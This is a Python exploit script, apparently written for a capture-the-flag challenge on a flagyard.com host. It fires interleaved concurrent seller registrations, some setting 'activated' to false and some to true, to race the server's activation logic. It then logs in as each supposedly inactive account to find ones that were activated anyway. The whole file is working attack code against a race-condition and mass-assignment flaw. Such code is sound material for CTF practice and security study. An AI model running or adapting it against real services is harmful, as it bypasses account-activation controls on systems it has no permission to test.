import requests, json, threading, time, random, string

BASE = "http://k23cb3ed9be5ca4145b79cab0f5dab33a.playat.flagyard.com"

def rand_name(prefix):
    return prefix + ''.join(random.choices(string.ascii_lowercase, k=8))

N_ROUNDS = 15
PAIRS_PER_ROUND = 8  # concurrent false-regs per round, interleaved with true-regs

false_users = []
lock = threading.Lock()

def do_false_reg():
    uname = rand_name("rf_")
    body = json.dumps({"username": uname, "password": "p", "bio": "b", "activated": False})
    try:
        r = requests.post(f"{BASE}/register/seller", data=body, headers={"Content-Type":"application/json"}, timeout=15)
        with lock:
            false_users.append((uname, r.status_code, r.text[:50]))
    except Exception as e:
        with lock:
            false_users.append((uname, "EXC", str(e)[:80]))

def do_true_reg():
    uname = rand_name("rt_")
    body = json.dumps({"username": uname, "password": "p", "bio": "b", "activated": True})
    try:
        requests.post(f"{BASE}/register/seller", data=body, headers={"Content-Type":"application/json"}, timeout=15)
    except Exception:
        pass

for round_i in range(N_ROUNDS):
    threads = []
    for _ in range(PAIRS_PER_ROUND):
        threads.append(threading.Thread(target=do_false_reg))
        threads.append(threading.Thread(target=do_true_reg))
    random.shuffle(threads)
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    print(f"round {round_i} done, total false_users so far: {len(false_users)}")

print("=== checking logins for all false-registered users ===")
anomalies = []
for uname, code, text in false_users:
    if code != 200:
        continue
    r = requests.post(f"{BASE}/login/seller", json={"username": uname, "password": "p"}, timeout=15)
    if "not activated" not in r.text:
        anomalies.append((uname, r.status_code, r.text[:120]))

print(f"Total false regs attempted: {len(false_users)}")
print(f"Anomalies (possibly activated): {len(anomalies)}")
for a in anomalies:
    print(a)
